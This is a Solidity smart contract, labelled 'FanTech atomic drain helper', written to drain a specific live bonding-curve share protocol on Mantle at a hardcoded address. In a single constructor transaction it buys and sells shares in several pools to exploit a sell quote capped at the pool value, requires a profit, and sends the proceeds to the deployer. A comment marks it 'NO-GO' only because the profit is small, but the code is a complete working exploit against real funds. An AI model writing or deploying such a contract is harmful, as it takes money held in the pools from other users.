// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IFanTechX {
    function buyShares(address sharesSubject) external payable;
    function sellShares(address sharesSubject, uint256 amount) external;
    function getBuyPriceAfterFee(address sharesSubject, uint256 amount) external view returns (uint256);
    function balanceOf(address sharesSubject, address account) external view returns (uint256);
}

/// @title EX-56 FanTech atomic drain helper (Mantle)
/// @notice Single-transaction constructor: buys/sells the three live bond-curve pools
///         whose sell quote is capped at whole pool.value, then refunds all MNT to the
///         deployer (msg.sender). No owner, no storage, no persistent callable contract.
///         VERDICT NO-GO (profit < $5); complete guarded artifact only.
contract FanTechDrain {
    IFanTechX constant FT = IFanTechX(0x53167401aeebFf5677C31E1DDA945628422D7Ed2);

    constructor(address[] memory subjects, uint256[] memory buys) payable {
        require(subjects.length == buys.length && subjects.length > 0, "bad args");
        for (uint256 i = 0; i < subjects.length; i++) {
            address s = subjects[i];
            uint256 n = buys[i];
            require(n > 0 && n <= 4, "bad buys");
            for (uint256 k = 0; k < n; k++) {
                uint256 cost = FT.getBuyPriceAfterFee(s, 1);
                FT.buyShares{value: cost}(s);
            }
            uint256 bal = FT.balanceOf(s, address(this));
            require(bal > 0, "no shares");
            FT.sellShares(s, bal);
        }
        require(address(this).balance >= msg.value + 1 ether, "profit below 1 MNT");
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok, "mnt refund failed");
    }
    receive() external payable {}
}
